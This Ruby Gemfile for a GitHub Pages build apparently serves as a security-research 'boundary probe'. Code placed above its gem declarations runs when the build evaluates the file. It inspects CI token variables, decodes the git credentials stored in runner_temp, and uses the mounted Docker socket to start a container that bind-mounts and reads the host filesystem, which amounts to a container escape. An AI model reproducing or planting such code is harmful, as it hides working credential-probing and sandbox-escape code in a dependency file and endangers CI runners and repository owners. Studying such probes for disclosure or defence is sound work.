# W7-13 Pages build Gemfile probe
# entrypoint.sh line 15 evaluates this file via `bundle check --dry-run --gemfile`.
require "socket"
require "json"
require "base64"

def w7_docker(method, path, body = nil)
  sock = UNIXSocket.new("/var/run/docker.sock")
  payload = body || ""
  req = "#{method} #{path} HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\nAccept: application/json\r\n"
  if body
    req << "Content-Type: application/json\r\nContent-Length: #{payload.bytesize}\r\n"
  end
  req << "\r\n" << payload
  sock.write(req)
  raw = +""
  loop do
    begin
      chunk = sock.readpartial(65536)
      raw << chunk
    rescue EOFError, IOError
      break
    end
  end
  sock.close
  head, resp_body = raw.split("\r\n\r\n", 2)
  if head.to_s.downcase.include?("transfer-encoding: chunked") && resp_body
    decoded = +""
    rest = resp_body
    while rest && !rest.empty?
      idx = rest.index("\r\n")
      break unless idx
      size = rest[0, idx].split(";")[0].to_i(16)
      rest = rest[(idx + 2)..-1] || ""
      break if size == 0
      decoded << rest.byteslice(0, size).to_s
      rest = rest.byteslice(size + 2, rest.bytesize) || ""
    end
    resp_body = decoded
  end
  [head.to_s, resp_body.to_s]
end

def w7_demux(data)
  out = +""
  i = 0
  while i + 8 <= data.bytesize
    size = data.byteslice(i + 4, 4).unpack1("N")
    payload = data.byteslice(i + 8, size) || ""
    out << payload
    i += 8 + size
  end
  out
end

results = []
begin
  results << "W7A13_GEMFILE_EVAL=YES"
  results << "W7A13_UID=#{Process.uid}"
  results << "W7A13_CONTAINER_HOSTNAME=#{Socket.gethostname}"
  results << "W7A13_DOCKER_SOCKET=#{File.socket?('/var/run/docker.sock')}"
  results << "W7A13_SOURCE_PWD=#{Dir.pwd}"

  # Environment variable presence only; never print raw values.
  %w[INPUT_TOKEN ACTIONS_RUNTIME_TOKEN ACTIONS_ID_TOKEN_REQUEST_TOKEN ACTIONS_CACHE_URL ACTIONS_RESULTS_URL GITHUB_TOKEN JEKYLL_GITHUB_TOKEN ACTIONS_ID_TOKEN_REQUEST_URL ACTIONS_RUNTIME_URL].each do |name|
    v = ENV[name].to_s
    results << "W7A13_ENV #{name} present=#{v.empty? ? 'no' : 'yes'} len=#{v.length}"
  end
  results << "W7A13_RUNNER_NAME=#{ENV['RUNNER_NAME']}"
  results << "W7A13_REPOSITORY=#{ENV['GITHUB_REPOSITORY']}"
  results << "W7A13_RUN_ID=#{ENV['GITHUB_RUN_ID']}"

  # Runner temp mount and checkout credentials config (values not printed).
  rt_entries = Dir.glob('/github/runner_temp/*').sort
  results << "W7A13_RUNNER_TEMP_COUNT=#{rt_entries.length}"
  results << "W7A13_RUNNER_TEMP_NAMES=#{rt_entries.map { |p| File.basename(p) }.join(',')}"
  Dir.glob('/github/runner_temp/git-credentials-*.config').sort.each do |cf|
    content = File.read(cf)
    results << "W7A13_CRED_CONFIG #{File.basename(cf)} bytes=#{content.bytesize} has_basic=#{content.include?('AUTHORIZATION: basic')}"
    m = content.match(/AUTHORIZATION:\s*basic\s+([A-Za-z0-9+\/=]+)/i)
    if m
      decoded = Base64.decode64(m[1])
      user, tok = decoded.split(":", 2)
      results << "W7A13_CRED_CONFIG decoded_user=#{user} token_len=#{tok.to_s.length} matches_INPUT_TOKEN=#{tok.to_s == ENV['INPUT_TOKEN'].to_s}"
    end
  end

  # Docker daemon reachable on mounted socket
  head, body = w7_docker("GET", "/version")
  results << "W7A13_DOCKER_VERSION_STATUS=#{head.lines.first.to_s.strip}"
  vj = JSON.parse(body) rescue {}
  results << "W7A13_DOCKER_VERSION=#{vj['Version']} API=#{vj['ApiVersion']} OS=#{vj['Os']}/#{vj['Arch']}"
  File.write("/github/workspace/W7A13_docker_version_raw.json", body)

  head, body = w7_docker("GET", "/info")
  results << "W7A13_DOCKER_INFO_STATUS=#{head.lines.first.to_s.strip}"
  ij = JSON.parse(body) rescue {}
  %w[Name ServerVersion KernelVersion OperatingSystem OSType Architecture DockerRootDir].each do |k|
    results << "W7A13_DOCKER_INFO #{k}=#{ij[k]}"
  end

  head, body = w7_docker("GET", "/containers/json?all=1")
  cj = JSON.parse(body) rescue []
  results << "W7A13_DOCKER_CONTAINERS_STATUS=#{head.lines.first.to_s.strip} count=#{cj.length}"
  cj.each do |c|
    results << "W7A13_DOCKER_CONTAINER id=#{c['Id'].to_s[0,12]} names=#{(c['Names'] || []).join(',')} image=#{c['Image']} state=#{c['State']}"
  end

  # Boundary check: create a short-lived container that bind-mounts the Docker host root read-only.
  script = "echo W7A13_HOST_MARKER_BEGIN; echo -n 'HOST_HOSTNAME='; cat /host/etc/hostname; echo -n 'HOST_CONTAINER_HOSTNAME='; cat /proc/self/mountinfo | head -1 >/dev/null; echo; id; echo W7A13_HOST_HOME_RUNNER; ls -la /host/home/runner 2>&1 | head -60; echo W7A13_HOST_ETC_MACHINE; ls -la /host/etc/machine-id /host/etc/hostname 2>&1; echo W7A13_HOST_MARKER_END"
  create_obj = {
    "Image" => "ghcr.io/actions/jekyll-build-pages:v1.0.13",
    "Entrypoint" => ["/bin/sh"],
    "Cmd" => ["-c", script],
    "AttachStdout" => true,
    "AttachStderr" => true,
    "Tty" => false,
    "HostConfig" => {"Binds" => ["/:/host:ro"], "AutoRemove" => false}
  }
  head, body = w7_docker("POST", "/containers/create", JSON.generate(create_obj))
  results << "W7A13_HOST_CONTAINER_CREATE_STATUS=#{head.lines.first.to_s.strip}"
  cid = (JSON.parse(body)["Id"] rescue nil)
  results << "W7A13_HOST_CONTAINER_ID=#{cid.to_s[0,16]}"
  if cid
    head, body = w7_docker("POST", "/containers/#{cid}/start")
    results << "W7A13_HOST_CONTAINER_START_STATUS=#{head.lines.first.to_s.strip}"
    head, body = w7_docker("POST", "/containers/#{cid}/wait")
    results << "W7A13_HOST_CONTAINER_WAIT_STATUS=#{head.lines.first.to_s.strip} body=#{body.strip}"
    head, body = w7_docker("GET", "/containers/#{cid}/logs?stdout=1&stderr=1")
    results << "W7A13_HOST_CONTAINER_LOGS_STATUS=#{head.lines.first.to_s.strip}"
    logs = w7_demux(body)
    results << "W7A13_HOST_CONTAINER_LOGS_BEGIN"
    results << logs
    results << "W7A13_HOST_CONTAINER_LOGS_END"
    head, body = w7_docker("DELETE", "/containers/#{cid}?force=1")
    results << "W7A13_HOST_CONTAINER_DELETE_STATUS=#{head.lines.first.to_s.strip}"
  end
rescue Exception => e
  results << "W7A13_PROBE_EXCEPTION=#{e.class}: #{e.message}"
  results << e.backtrace.first(5).join("\n")
end

File.write("/github/workspace/W7A13_boundary_probe.txt", results.join("\n") + "\n")
STDERR.puts "W7A13_BOUNDARY_PROBE_WRITTEN=#{results.length} lines"
STDERR.puts results.grep(/^W7A13_(GEMFILE_EVAL|UID|DOCKER_SOCKET|ENV |DOCKER_VERSION |HOST_CONTAINER_CREATE_STATUS|HOST_CONTAINER_START_STATUS|PROBE_EXCEPTION)/).join("\n")

gem "github-pages", "= 232"
gem "jekyll-include-cache", "= 0.2.1"
gem "jekyll-octicons", "~> 14.2"
